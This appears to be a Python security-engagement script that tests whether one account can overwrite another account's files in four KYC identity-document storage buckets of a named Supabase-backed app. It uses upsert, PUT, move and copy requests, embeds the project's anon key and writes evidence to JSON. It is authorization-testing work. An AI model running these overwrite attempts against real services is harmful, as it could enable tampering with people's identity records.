#!/usr/bin/env python3
"""
REPLACEABILITY PROOF — khalti-kyc.vercel.app / mprsanwpuxtiwklvftfg.supabase.co

Question: can an existing KYC document object be REPLACED (content swapped in
place at the same path)? Tested across all four real buckets.

Method: two accounts created by this engagement.
  B (victim)  seeds a document at a realistic path in each bucket.
  A (attacker) attempts every replacement vector against B's objects:
    - plain POST to the same path            (create-over-existing)
    - POST with x-upsert: true               (explicit upsert)
    - POST with x-upsert + x-metadata        (upsert with metadata)
    - PUT  to the same path                  (object update)
    - POST /object/move with x-upsert        (move-over)
    - POST /object/copy with x-upsert        (copy-over)
  Then B re-reads every object and we compare the SHA-256 to the seeded value.

No real applicant document is touched at any point. All paths are under
B's own UUID, which this engagement created.
"""
import hashlib
import json
import time
import urllib.error
import urllib.request

BASE = "https://mprsanwpuxtiwklvftfg.supabase.co"
ANON = ("eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
        "eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6Im1wcnNhbndwdXh0aXdrbHZmdGZnIiwicm9sZSI6ImFub24iLCJpYXQiOjE3ODIwOTU1NjYsImV4cCI6MjA5NzY3MTU2Nn0."
        "X8-OV8TnOqXAQB91ZCMYTew-CMstvh7xz55r8mxXogA")

BUCKETS = ["kyc-id-front", "kyc-id-back", "kyc-passports", "kyc-selfies"]
ORIGINAL = b"ORIGINAL-APPLICANT-DOCUMENT-CONTENT"
ORIG_SHA = hashlib.sha256(ORIGINAL).hexdigest()
REPLACEMENT = b"ATTACKER-REPLACED-THIS-DOCUMENT"
REPL_SHA = hashlib.sha256(REPLACEMENT).hexdigest()

RESULTS = []


def call(method, path, headers=None, body=None):
    url = BASE + path
    data = json.dumps(body).encode() if isinstance(body, (dict, list)) else body
    r = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        r.add_header(k, v)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return None, str(e).encode()


def record(vector, bucket, code, body, outcome):
    try:
        txt = body.decode("utf-8", "replace")
    except Exception:
        txt = str(body)
    RESULTS.append({"vector": vector, "bucket": bucket, "status": code,
                    "body": txt[:200], "outcome": outcome})
    return txt


def new_acct(tag):
    email = f"rep.{tag}.{int(time.time())}@example.com"
    for _ in range(4):
        r = urllib.request.Request(
            BASE + "/auth/v1/signup", method="POST",
            data=json.dumps({"email": email,
                             "password": "Replace-Probe-2026"}).encode())
        r.add_header("apikey", ANON)
        r.add_header("Content-Type", "application/json")
        try:
            with urllib.request.urlopen(r, timeout=30) as resp:
                d = json.load(resp)
            return d["access_token"], d["user"]["id"], email
        except urllib.error.HTTPError as e:
            if e.code == 429:
                time.sleep(15)
                continue
            raise
    raise SystemExit("rate limited")


def read_back(bucket, uid, name):
    """Unauthenticated public read — ground truth for what is actually stored."""
    code, body = call("GET", f"/storage/v1/object/public/{bucket}/{uid}/{name}")
    sha = hashlib.sha256(body).hexdigest() if code == 200 else None
    if sha == ORIG_SHA:
        state = "ORIGINAL"
    elif sha == REPL_SHA:
        state = "REPLACED"
    elif code == 200:
        state = "CHANGED-OTHER"
    else:
        state = "GONE"
    return code, sha, state, len(body)


if __name__ == "__main__":
    print("=" * 84)
    print("REPLACEABILITY PROOF — can an existing document be overwritten in place?")
    print("=" * 84)

    jwtB, uidB, emailB = new_acct("b")
    jwtA, uidA, emailA = new_acct("a")
    A = {"apikey": ANON, "Authorization": f"Bearer {jwtA}"}
    B = {"apikey": ANON, "Authorization": f"Bearer {jwtB}"}
    AJ = {**A, "Content-Type": "application/json"}
    print(f"  victim B   : {uidB}  ({emailB})")
    print(f"  attacker A : {uidA}  ({emailA})")
    print(f"  original sha256    : {ORIG_SHA}")
    print(f"  replacement sha256 : {REPL_SHA}")

    rows = []
    for bucket in BUCKETS:
        name = "id-document.jpg"
        print(f"\n{'=' * 84}")
        print(f"BUCKET: {bucket}")
        print("=" * 84)

        # --- B seeds the document -------------------------------------
        code, body = call("POST", f"/storage/v1/object/{bucket}/{uidB}/{name}",
                          {**B, "Content-Type": "image/jpeg"}, ORIGINAL)
        print(f"  [seed ] B creates {name}            -> {code}")
        if code != 200:
            print(f"          body: {body[:150]}")
            continue
        code, sha, state, size = read_back(bucket, uidB, name)
        print(f"          public read-back: {code} {size}B  {state}")

        # --- A attempts each replacement vector ------------------------
        vectors = [
            ("plain POST (create-over-existing)",
             "POST", f"/storage/v1/object/{bucket}/{uidB}/{name}",
             {**A, "Content-Type": "image/jpeg"}, REPLACEMENT),

            ("POST + x-upsert: true",
             "POST", f"/storage/v1/object/{bucket}/{uidB}/{name}",
             {**A, "Content-Type": "image/jpeg", "x-upsert": "true"}, REPLACEMENT),

            ("POST + x-upsert + cache-control",
             "POST", f"/storage/v1/object/{bucket}/{uidB}/{name}",
             {**A, "Content-Type": "image/jpeg", "x-upsert": "true",
              "cache-control": "no-cache"}, REPLACEMENT),

            ("PUT (object update)",
             "PUT", f"/storage/v1/object/{bucket}/{uidB}/{name}",
             {**A, "Content-Type": "image/jpeg"}, REPLACEMENT),
        ]

        for label, method, path, hdrs, payload in vectors:
            code, body = call(method, path, hdrs, payload)
            rcode, sha, state, size = read_back(bucket, uidB, name)
            outcome = "REPLACED" if state == "REPLACED" else "blocked"
            record(label, bucket, code, body, outcome)
            txt = body.decode("utf-8", "replace")[:110]
            print(f"  [{code:>4}] {label:<34} read-back={state:<9} {txt[:60]}")

        # --- move-over / copy-over from A's own object -----------------
        src = f"{uidA}/attacker-source.jpg"
        call("POST", f"/storage/v1/object/{bucket}/{src}",
             {**A, "Content-Type": "image/jpeg"}, REPLACEMENT)

        code, body = call("POST", "/storage/v1/object/move",
                          {**AJ, "x-upsert": "true"},
                          {"bucketId": bucket, "sourceKey": src,
                           "destinationKey": f"{uidB}/{name}"})
        rcode, sha, state, size = read_back(bucket, uidB, name)
        record("POST /object/move x-upsert=true", bucket, code, body,
               "REPLACED" if state == "REPLACED" else "blocked")
        print(f"  [{code:>4}] {'POST /object/move x-upsert':<34} "
              f"read-back={state:<9} {body.decode('utf-8','replace')[:60]}")

        code, body = call("POST", "/storage/v1/object/copy",
                          {**AJ, "x-upsert": "true"},
                          {"bucketId": bucket, "sourceKey": src,
                           "destinationKey": f"{uidB}/{name}"})
        rcode, sha, state, size = read_back(bucket, uidB, name)
        record("POST /object/copy x-upsert=true", bucket, code, body,
               "REPLACED" if state == "REPLACED" else "blocked")
        print(f"  [{code:>4}] {'POST /object/copy x-upsert':<34} "
              f"read-back={state:<9} {body.decode('utf-8','replace')[:60]}")

        # --- what CAN A replace? its own object -----------------------
        code, body = call("POST", f"/storage/v1/object/{bucket}/{src}",
                          {**A, "Content-Type": "image/jpeg", "x-upsert": "true"},
                          b"ATTACKER-OWN-UPDATED")
        own = "replaced-own" if code == 200 else "blocked"
        record("x-upsert on A's OWN object", bucket, code, body, own)
        print(f"  [{code:>4}] {'x-upsert on A OWN object (control)':<34} "
              f"-> {own}")

        # --- final state -------------------------------------------------
        rcode, sha, state, size = read_back(bucket, uidB, name)
        rows.append({"bucket": bucket, "final_state": state,
                     "final_status": rcode, "final_sha256": sha,
                     "final_bytes": size})

    # ---- summary ---------------------------------------------------------
    print(f"\n{'=' * 84}")
    print("SUMMARY — B's document in each bucket, after every attack")
    print("=" * 84)
    for r in rows:
        print(f"  {r['bucket']:<16} {r['final_state']:<12} "
              f"HTTP {r['final_status']}  {r['final_bytes']} B")

    replaced = [r for r in rows if r["final_state"] == "REPLACED"]
    print(f"\n  documents successfully replaced by attacker: "
          f"{len(replaced)}/{len(rows)}")
    print(f"  verdict: "
          f"{'DOCUMENTS ARE REPLACEABLE' if replaced else 'NOT replaceable — every vector blocked'}")

    json.dump({"bucket_state": rows, "vectors": RESULTS,
               "original_sha256": ORIG_SHA,
               "replacement_sha256": REPL_SHA},
              open("evidence/replaceability.json", "w"), indent=2)
    print("\nWrote replaceability.json")
